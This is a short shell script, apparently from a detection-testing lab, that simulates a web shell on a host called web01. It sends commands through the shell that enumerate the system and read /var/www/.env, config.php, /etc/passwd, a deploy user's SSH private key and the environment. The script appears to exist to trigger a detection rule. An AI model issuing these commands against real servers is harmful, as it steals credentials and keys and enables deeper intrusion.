#!/bin/sh
# A web shell dropped on web01, then commands run through it (T1505.003). Every command the shell
# runs makes web01 start a program as www-data, which is what R10 catches.
STEP_TOTAL=5; . /lab/attacks/lib.sh
use_ip
shell=$(pick 1 uploads/cmd.php uploads/up.php images/avatar.php)
step "Planting a web shell at /$shell"
hit "/$shell?cmd=echo+planted"
step "Confirming it runs commands (whoami / id)"
hit "/$shell?cmd=id"
hit "/$shell?cmd=whoami"
step "Enumerating web01 through the shell"
for c in "uname+-a" "hostname" "ps+aux" "ls+-la+/var/www"; do hit "/$shell?cmd=$c"; nap; done
step "Reading the application's secrets"
for c in "cat+/var/www/.env" "cat+/var/www/config.php" "cat+/etc/passwd"; do hit "/$shell?cmd=$c"; nap; done
step "Using the shell to look for a way deeper into the network"
for c in "cat+/home/deploy/.ssh/id_rsa" "cat+/etc/hosts" "env"; do hit "/$shell?cmd=$c"; nap; done
say "web shell active on web01; secrets and network details read"
done_attack "web shell finished"
